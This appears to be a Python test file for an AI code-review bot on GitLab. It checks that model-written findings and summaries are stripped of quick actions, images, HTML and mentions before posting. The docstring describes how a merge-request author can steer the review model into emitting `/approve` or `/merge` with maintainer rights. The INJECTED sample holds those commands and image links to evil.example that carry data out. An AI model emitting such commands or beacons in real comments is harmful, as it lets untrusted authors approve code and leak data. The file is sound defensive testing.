"""What a review model wrote is posted as the bot only after the chat answer's
rules: no GitLab quick action, no image, no raw HTML, no live mention.

The review models read the author's diff and description, so an author can
steer what they write. A finding's title, reasoning and body went into the
comment verbatim, and GitLab runs a line such as `/approve` or `/merge` in a
note with the rights of whoever posted it: the connection's account, often a
maintainer. An image in it fetched a stranger's URL when the comment was
viewed. The PR-chat answers already went through `clean_answer`; the review
path, reading the same untrusted text, did not.
"""

from __future__ import annotations

import re
from types import SimpleNamespace

from src.review.models import Finding, FindingSeverity, Hunk, PullRequest
from src.review.providers.base import _format_finding_body, _format_unanchored

INJECTED = ("Issue here.\n/approve\n  /merge\n![x](https://evil.example/?d=abc)\n"
            "<img src=https://evil.example/p.png>\ncc @maintainer")


def _finding() -> Finding:
    return Finding(file_path="a.py", line=1, severity=FindingSeverity.WARNING,
                   title="t ![t](https://evil.example/t)", body=INJECTED,
                   reasoning="r\n/label ~merged", rule_id="x.y", agent="defect")


def _pr() -> PullRequest:
    return PullRequest(
        provider="gitlab", repo="acme/api", number=3, title="t", description="",
        author="a", base_ref="main", base_sha="b", head_ref="f", head_sha="h" * 40,
        state="open", url="https://gitlab.com/acme/api/-/merge_requests/3",
        hunks=[Hunk(file_path="a.py", old_file_path="a.py", old_start=1, old_count=1,
                    new_start=1, new_count=1, content="@@ -1 +1 @@\n+x = 1\n")])


def _live(text: str) -> list[str]:
    """What a renderer or GitLab would act on: quick-action lines, images, tags, pings."""
    found = re.findall(r"^[ \t]*/[A-Za-z_][\w\-]*", text, re.MULTILINE)
    found += re.findall(r"!\[[^\]]*\]\(", text)
    found += re.findall(r"<img", text)
    found += re.findall(r"(?<![`\w])@maintainer", text)
    return found + (["evil.example image"] if "](https://evil.example" in text else [])


def test_an_inline_comment_carries_nothing_live():
    body = _format_finding_body(_finding(), "<!-- celmis:x -->")
    assert _live(body) == [], body
    assert "Issue here." in body and "`/approve`" in body


def test_the_summary_list_of_unanchored_findings_carries_nothing_live():
    text = _format_unanchored([_finding()], _pr())
    assert _live(text) == [], text


def test_code_in_a_finding_is_left_as_it_is():
    f = Finding(file_path="a.py", line=1, title="t",
                body="Use this:\n```\n/usr/bin/env python\n```\nand `a < b`.")
    body = _format_finding_body(f)
    assert "```\n/usr/bin/env python\n```" in body and "`a < b`" in body


def test_the_description_complement_carries_nothing_live():
    from src.review.pr_summary import complement_description

    client = SimpleNamespace(generate=lambda **kw: SimpleNamespace(
        text=INJECTED, input_tokens=1, output_tokens=1, cost_usd=None))
    out = complement_description(_pr(), "author text", "insights", llm_client=client)
    assert out.text and _live(out.text) == [], out.text
